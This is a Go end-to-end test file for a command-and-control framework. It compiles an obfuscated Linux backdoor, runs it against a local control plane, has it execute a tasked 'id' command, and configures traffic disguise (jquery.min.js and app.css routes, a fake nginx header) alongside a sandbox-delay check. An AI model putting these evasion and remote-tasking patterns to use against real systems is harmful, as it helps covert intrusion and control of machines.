//go:build e2e

// 控制面端到端冒烟：用真实编译出的 Linux 后门打真实控制面。
//
// 覆盖三件事：
//  1. 正常链路——上线 → 心跳 → 取任务 → 回报结果，确认新的会话状态机
//     （先校验载荷、后提升会话）没有误伤正常后门。
//  2. 攻击面回归——伪造同一标识的握手与上线载荷，确认既顶替不了真实会话，
//     也不会凭空多出主机行。
//  3. 塑形配置驱动控制面形态（TestBeaconProfileShapes）——同一监听器下旧形态与
//     新形态并存：URI 后缀池、心跳 GET 化与请求/响应伪装字段都按本地 profile 生效。
//
// 编译后门要几十秒，默认不进常规测试；显式开启：
//
//	go test -tags e2e -run TestBeacon -timeout 30m ./internal/httpworker/httplisten/
package httplisten

import (
	"bytes"
	"encoding/hex"
	"encoding/json"
	"net"
	"net/http"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"xuantong/internal/httpworker/builder"
	"xuantong/internal/httpworker/hostmgr"
	"xuantong/pkg/beaconprofile"
	"xuantong/pkg/model"
	"xuantong/sdk/routes"
)

func TestBeaconEndToEnd(t *testing.T) {
	api := routes.Generate("e2ectl", routes.ControlCount)
	env := newTestEnv(t, func(p *beaconprofile.Profile) {
		p.Scheduler.SleepSeconds = 2
		p.Scheduler.JitterPercent = 0
		p.Scheduler.MaxRetry = 3
		p.Scheduler.RetryBackoffSeconds = 1
		p.Scheduler.RetryBackoffMaxSeconds = 4
	}, api...)

	repoRoot, err := filepath.Abs("../../..")
	if err != nil {
		t.Fatalf("定位仓库根目录失败：%v", err)
	}
	host, port, err := net.SplitHostPort(strings.TrimPrefix(env.srv.URL, "http://"))
	if err != nil {
		t.Fatalf("解析控制面地址失败：%v", err)
	}

	b := &builder.Builder{
		BeaconsDir: filepath.Join(repoRoot, "internal/httpworker/builder/beacons"),
		Protocol:   "http",
		WorkDir:    filepath.Join(t.TempDir(), "temp"),
		OutputDir:  filepath.Join(t.TempDir(), "out"),
		Server:     host,
		Port:       port,
		Control:    api,
		// 数据面本轮不参与，填合法占位值即可（编译期会写进后门配置）。
		ResourceServer: "127.0.0.1",
		ResourcePort:   "27003",
		Data:           routes.Generate("e2edata", routes.DataCount),
		RSAPublicKey:   env.pubPEM,
		BeaconSalt:     "xuantong-e2e-salt",
		// 监听器秘密：编译期用它派生载荷密钥，握手时监听器用它校验载荷证明。
		PayloadSecret: env.payloadSecret,
		GoBin:         "go",
		MangleBin:     filepath.Join(repoRoot, "build/tools/Mangle"),
	}
	b.SetProfile(env.profile)
	art, err := b.Beacons(builder.Options{OS: "linux", Arch: "amd64", CGO: "no"})
	if err != nil {
		t.Fatalf("编译后门失败：%v", err)
	}
	t.Logf("后门产物：%s（%s）", art.Path, art.Size)

	var out bytes.Buffer
	cmd := exec.Command(art.Path)
	cmd.Stdout = &out
	cmd.Stderr = &out
	if err := cmd.Start(); err != nil {
		t.Fatalf("启动后门失败：%v", err)
	}
	defer func() {
		_ = cmd.Process.Kill()
		_, _ = cmd.Process.Wait()
		t.Logf("后门输出：\n%s", out.String())
	}()

	// 1) 上线：后门启动有 10 秒沙箱延时检测，等主机行落库。
	var info model.HostInfo
	deadline := time.Now().Add(120 * time.Second)
	for time.Now().Before(deadline) {
		if err := model.DB.Where("hostname <> ''").First(&info).Error; err == nil {
			break
		}
		time.Sleep(500 * time.Millisecond)
	}
	if info.Id == "" {
		t.Fatalf("后门未在期限内上线，后门输出：\n%s", out.String())
	}
	if !env.hosts.HasActive(info.Id) {
		t.Fatalf("主机 %s 上线后应有活跃会话", info.Id)
	}
	t.Logf("主机已上线：%s（%s/%s）", info.Id, info.Hostname, info.OsType)

	// 2) 心跳 → 取任务 → 回报结果。
	token := hostmgr.NewToken()
	if err := model.DB.Create(&model.TaskLog{
		Id: "e2e-task", HostId: info.Id, Username: "e2e", Type: "0xA1",
		TaskContent: "id", TaskTime: time.Now().Unix(), Token: token,
	}).Error; err != nil {
		t.Fatalf("写入任务日志失败：%v", err)
	}
	env.hosts.Queue(info.Id, hostmgr.Task{
		ID: "e2e-task", Type: "0xA1", Content: "id", Token: token,
	})

	var logRec model.TaskLog
	deadline = time.Now().Add(60 * time.Second)
	for time.Now().Before(deadline) {
		if err := model.DB.Where("id=?", "e2e-task").First(&logRec).Error; err == nil &&
			logRec.Result != "" {
			break
		}
		time.Sleep(500 * time.Millisecond)
	}
	if logRec.Result == "" {
		t.Fatalf("后门未回报命令结果，后门输出：\n%s", out.String())
	}
	if !strings.Contains(logRec.Result, "uid=") {
		t.Fatalf("命令结果不正确：%q", logRec.Result)
	}
	t.Logf("任务结果已回写：%q", strings.TrimSpace(logRec.Result))

	// 3) 攻击面回归：伪造同标识握手 + 上线载荷。
	before, ok := env.hosts.ActiveKey(info.Id)
	if !ok {
		t.Fatal("应有活跃会话")
	}
	// 伪造者冒用真实后门的载荷标识：握手能算出有效证明，但会话不该被顶替。
	imposterSalt, err := hex.DecodeString(art.PayloadSalt)
	if err != nil {
		t.Fatalf("解析载荷标识失败：%v", err)
	}
	imposter := &testBeacon{env: env, id: info.Id, salt: imposterSalt}
	imposter.doHandshake()
	if status := imposter.alive(); status != env.profile.Response.StatusInvalidSession {
		t.Fatalf("伪造上线状态 = %d，期望会话失效 %d", status, env.profile.Response.StatusInvalidSession)
	}
	after, ok := env.hosts.ActiveKey(info.Id)
	if !ok || string(after) != string(before) {
		t.Fatalf("活跃会话被顶替：%x -> %x", before, after)
	}
	var rows int64
	model.DB.Model(&model.HostInfo{}).Count(&rows)
	if rows != 1 {
		t.Fatalf("主机行数 = %d，期望 1（伪造握手不应新增主机行）", rows)
	}

	// 4) 真实后端心跳照常：活跃时间继续推进。
	first, _ := env.hosts.AliveTime(info.Id)
	deadline = time.Now().Add(30 * time.Second)
	for time.Now().Before(deadline) {
		if last, _ := env.hosts.AliveTime(info.Id); last > first {
			return
		}
		time.Sleep(500 * time.Millisecond)
	}
	t.Fatalf("伪造握手后真实后端心跳停止，后门输出：\n%s", out.String())
}

// TestBeaconProfileShapes 覆盖塑形配置驱动控制面形态的端到端链路：
//  1. 同一监听器下旧形态（精确路径 + POST + 无伪装字段）与新形态（URI 后缀池 +
//     GET 心跳 + 伪装字段）并存互通——存量载荷不受形状变更影响。
//  2. 旧形态载荷照常取任务：精确路径 + POST 未被形状变更打断。
//
// 塑形配置由部署者在监听器本地配置里维护，改动只在重启后生效；
// 「改配置 → 重启 → 新形态生效」由 internal/httpworker 的启动快照用例覆盖。
func TestBeaconProfileShapes(t *testing.T) {
	api := routes.Generate("e2eshape", routes.ControlCount)
	env := newTestEnv(t, func(p *beaconprofile.Profile) {
		p.Scheduler.SleepSeconds = 2
		p.Scheduler.JitterPercent = 0
		p.Scheduler.MaxRetry = 3
		p.Scheduler.RetryBackoffSeconds = 1
		p.Scheduler.RetryBackoffMaxSeconds = 4
		// 新形态：URI 后缀池 + 心跳 GET 化 + 请求/响应伪装字段。
		p.Shapes.Alive.Suffixes = []string{"jquery.min.js"}
		p.Shapes.Heartbeat.Suffixes = []string{"app.css"}
		p.Shapes.Heartbeat.MethodGET = true
		p.Transport.ExtraFields = map[string]string{"x-trace": "e2e"}
		p.Response.ExtraFields = map[string]string{"ret": "0"}
		p.Response.Headers = map[string]string{"Server": "nginx"}
	}, api...)

	// --- 旧形态载荷：精确路径 + POST ---
	legacy := env.newBeacon()
	legacy.handshake()

	// --- 新形态载荷：真实编译出的后门，带后缀池与 GET 心跳 ---
	repoRoot, err := filepath.Abs("../../..")
	if err != nil {
		t.Fatalf("定位仓库根目录失败：%v", err)
	}
	host, port, err := net.SplitHostPort(strings.TrimPrefix(env.srv.URL, "http://"))
	if err != nil {
		t.Fatalf("解析控制面地址失败：%v", err)
	}
	b := &builder.Builder{
		BeaconsDir: filepath.Join(repoRoot, "internal/httpworker/builder/beacons"),
		Protocol:   "http",
		WorkDir:    filepath.Join(t.TempDir(), "temp"),
		OutputDir:  filepath.Join(t.TempDir(), "out"),
		Server:     host,
		Port:       port,
		Control:    api,
		// 数据面本轮不参与，填合法占位值即可（编译期会写进后门配置）。
		ResourceServer: "127.0.0.1",
		ResourcePort:   "27003",
		Data:           routes.Generate("e2eshape-data", routes.DataCount),
		RSAPublicKey:   env.pubPEM,
		BeaconSalt:     "xuantong-e2e-shape-salt",
		// 监听器秘密：编译期用它派生载荷密钥，握手时监听器用它校验载荷证明。
		PayloadSecret: env.payloadSecret,
		GoBin:         "go",
		MangleBin:     filepath.Join(repoRoot, "build/tools/Mangle"),
	}
	b.SetProfile(env.profile)
	art, err := b.Beacons(builder.Options{OS: "linux", Arch: "amd64", CGO: "no"})
	if err != nil {
		t.Fatalf("编译后门失败：%v", err)
	}
	t.Logf("后门产物：%s（%s）", art.Path, art.Size)

	var out bytes.Buffer
	cmd := exec.Command(art.Path)
	cmd.Stdout = &out
	cmd.Stderr = &out
	if err := cmd.Start(); err != nil {
		t.Fatalf("启动后门失败：%v", err)
	}
	defer func() {
		_ = cmd.Process.Kill()
		_, _ = cmd.Process.Wait()
		t.Logf("后门输出：\n%s", out.String())
	}()

	// 1) 新形态后门上线：请求落在带后缀的路由上。
	var real model.HostInfo
	deadline := time.Now().Add(120 * time.Second)
	for time.Now().Before(deadline) {
		var rows []model.HostInfo
		model.DB.Find(&rows)
		for _, r := range rows {
			if r.Id != legacy.id {
				real = r
				break
			}
		}
		if real.Id != "" {
			break
		}
		time.Sleep(500 * time.Millisecond)
	}
	if real.Id == "" {
		t.Fatalf("新形态后门未在期限内上线，后门输出：\n%s", out.String())
	}
	t.Logf("新形态主机已上线：%s", real.Id)

	// 等到第一次 GET 心跳落地：证明 GET 形态与后缀池都生效。
	deadline = time.Now().Add(60 * time.Second)
	for time.Now().Before(deadline) {
		if hasReq(env.seenReqs(), "GET", "/app.css") {
			break
		}
		time.Sleep(500 * time.Millisecond)
	}
	reqs := env.seenReqs()
	if !hasReq(reqs, "POST", "/jquery.min.js") {
		t.Fatalf("新形态后门未走带后缀的上线路由，请求记录：%v", reqs)
	}
	if !hasReq(reqs, "GET", "/app.css") {
		t.Fatalf("新形态后门未走 GET 心跳，请求记录：%v", reqs)
	}
	if !hasReqExact(reqs, "POST", env.profile.MountPath()+api[0]) {
		t.Fatalf("旧形态后门未走精确路径上线，请求记录：%v", reqs)
	}

	// 2) 旧形态载荷照常取任务：精确路径 + POST 未被形状变更打断。
	token := hostmgr.NewToken()
	if err := model.DB.Create(&model.TaskLog{
		Id: "shape-task", HostId: legacy.id, Username: "e2e", Type: "0xA1",
		TaskContent: "id", TaskTime: time.Now().Unix(), Token: token,
	}).Error; err != nil {
		t.Fatalf("写入任务日志失败：%v", err)
	}
	env.hosts.Queue(legacy.id, hostmgr.Task{
		ID: "shape-task", Type: "0xA1", Content: "id", Token: token,
	})
	task, status := legacy.heartbeat()
	if status != env.profile.Response.StatusOK || task == nil || task.Id != "shape-task" {
		t.Fatalf("旧形态载荷取任务失败：status=%d task=%+v", status, task)
	}
}

// probeControl 向指定前缀下的控制面路由发一个空请求，返回状态码、响应头，
// 以及「是否落在控制面路由上」（落到伪装页就不是控制面信封）。
func probeControl(t *testing.T, env *testEnv, prefix, route string) (int, http.Header, bool) {
	t.Helper()
	resp, err := http.Post(env.srv.URL+prefix+route, "application/json", strings.NewReader(""))
	if err != nil {
		t.Fatalf("探针请求失败：%v", err)
	}
	defer resp.Body.Close()
	var raw map[string]json.RawMessage
	_ = json.NewDecoder(resp.Body).Decode(&raw)
	_, isControl := raw[env.profile.Envelope.MsgField]
	return resp.StatusCode, resp.Header, isControl
}

// hasReq 判断是否出现过指定方法 + 路径后缀的请求。
func hasReq(reqs []string, method, pathSuffix string) bool {
	for _, r := range reqs {
		if strings.HasPrefix(r, method+" ") && strings.HasSuffix(r, pathSuffix) {
			return true
		}
	}
	return false
}

// hasReqExact 判断是否出现过指定方法 + 完整路径的请求。
func hasReqExact(reqs []string, method, path string) bool {
	for _, r := range reqs {
		if r == method+" "+path {
			return true
		}
	}
	return false
}
